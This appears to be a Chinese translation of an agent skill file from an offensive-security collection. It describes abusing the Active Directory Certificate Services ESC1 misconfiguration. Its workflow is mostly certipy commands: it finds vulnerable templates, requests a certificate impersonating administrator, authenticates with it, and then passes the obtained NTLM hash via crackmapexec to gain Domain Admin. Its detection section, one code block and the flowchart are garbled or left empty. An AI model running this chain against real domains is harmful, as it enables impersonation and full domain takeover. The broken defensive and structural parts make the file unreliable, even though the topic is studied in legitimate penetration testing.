---
name: ad-cs-esc1-abuse
title: AD CS 滥用 - ESC1（主体备用名称）
description: 利用 Active Directory 证书服务（AD CS）的错误配置，特别是 ESC1。通过基于一个过于宽松的模板请求证书 —— 该模板允许注册者提供主体备用名称（SAN）—— 攻击者可以冒充高权限用户（如 Domain Admins），并在整个 AD 环境中无缝提升权限。
platforms: [all]
severity_hint: 按实际影响评估（原难度：advanced）
tags: [adcs, esc1, privilege-escalation, active-directory, certificates, penetration-testing]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/active-directory/ad-cs-esc1-abuse/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# AD CS 滥用 - ESC1（主体备用名称）

## 使用场景
- 当在 Windows Active Directory 环境中操作，并发现部署了 Active Directory 证书服务（AD CS）（PKI 基础设施）时。
- 用于通过利用配置错误的证书模板，将普通域用户的权限大幅提升为 Domain Admin。


## 前置条件
- 目标环境的授权范围与交战规则
- 攻击/分析平台上已安装适当的工具
- 理解目标技术栈与架构
- 准备好用于记录发现与证据的文档模板

## 工作流程

### 阶段 1：识别 AD CS 与存在漏洞的模板（ESC1）

```text
# 概念：ESC1 ```

```bash
# certipy find -u user@domain.local -p Password123! -dc-ip 10.10.10.10 -vulnerable
```

### 阶段 2：请求证书

```bash
# 概念：使用存在漏洞的模板 certipy req -u user@domain.local -p Password123! -dc-ip 10.10.10.10 -ca CA-NAME -template VulnerableTemplate -upn administrator@domain.local
```

### 阶段 3：使用证书进行认证（Pass-the-Certificate）

```bash
# 概念：certipy auth -pfx administrator.pfx -dc-ip 10.10.10.10 -domain domain.local
```

### 阶段 4：验证访问

```bash
# crackmapexec smb 10.10.10.10 -u administrator -H [NTLM_HASH_OBTAINED_FROM_CERTIPY]
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[Find Template ] --> B{ESC1 Vulnerable ]}
    B -->|Yes| C[Request ]
    B -->|No| D[Check ]
    C --> E[Auth ]
```

## 🔵 蓝队检测与防御
- **审计模板**：**监控事件日志**：关键概念
| 概念 | 描述 |
|---------|-------------|
## 输出格式
```
Ad Cs Esc1 Abuse — 评估报告
============================================================
目标：[目标标识]
评估人员：[操作员姓名]
日期：[评估日期]
范围：[授权范围]
MITRE ATT&CK：[相关技术 ID]

发现摘要：
  [发现 1]：[严重程度] — [简要描述]
  [发现 2]：[严重程度] — [简要描述]

详细结果：
  阶段 1：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

  阶段 2：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

风险评级：[严重/高/中/低/信息]
建议：
  1. [立即修复步骤]
  2. [长期加固措施]
  3. [监控/检测改进]
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- SpecterOps：[Certified Pre-Owned（AD CS 白皮书）](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf)
- Certipy：[Certipy 文档](https://github.com/ly4k/Certipy)
- TryHackMe：[AD CS](https://tryhackme.com/room/adcs)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/active-directory/ad-cs-esc1-abuse/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
